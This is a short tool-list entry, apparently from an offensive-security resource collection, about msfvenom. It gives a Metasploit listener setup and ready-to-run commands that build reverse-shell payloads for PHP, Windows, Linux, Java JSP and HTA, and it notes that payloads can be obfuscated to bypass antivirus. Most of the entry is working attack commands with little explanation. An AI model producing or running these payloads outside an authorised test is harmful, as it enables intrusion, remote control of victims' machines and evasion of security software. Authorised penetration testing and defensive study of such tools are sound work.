---
name: "msfvenom"
url: "https://www.offensive-security.com/metasploit-unleashed/Msfvenom/"
tagline: "Payload creation"
order: 3
added: 2022-09-24
---

Msfvenom allows the creation of payloads for various operating systems in a wide range of formats. It also supports obfuscation of payloads for AV bypass.

**Set Up Listener**

```shell
use exploit/multi/handler 
set PAYLOAD windows/meterpreter/reverse_tcp 
set LHOST your-ip 
set LPORT listening-port 
run
```

#### Msfvenom Commands

**PHP:** 

```bash
msfvenom -p php/meterpreter/reverse_tcp lhost =192.168.0.9 lport=1234 R
```

**Windows:** 

```bash
msfvenom -p windows/shell/reverse_tcp LHOST=<IP> LPORT=<PORT> -f exe > shell-x86.exe
```

**Linux:** 

```bash
msfvenom -p linux/x86/shell/reverse_tcp LHOST=<IP> LPORT=<PORT> -f elf > shell-x86.elf
```

**Java:** 

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw > shell.jsp
```

**HTA:** 

```bash
msfvenom -p windows/shell_reverse_tcp lhost=192.168.1.3 lport=443 -f hta-psh > shell.hta
```

![image](https://user-images.githubusercontent.com/100603074/192070870-2e65fc9f-6534-42e2-af27-9d8b54a82f0b.png)
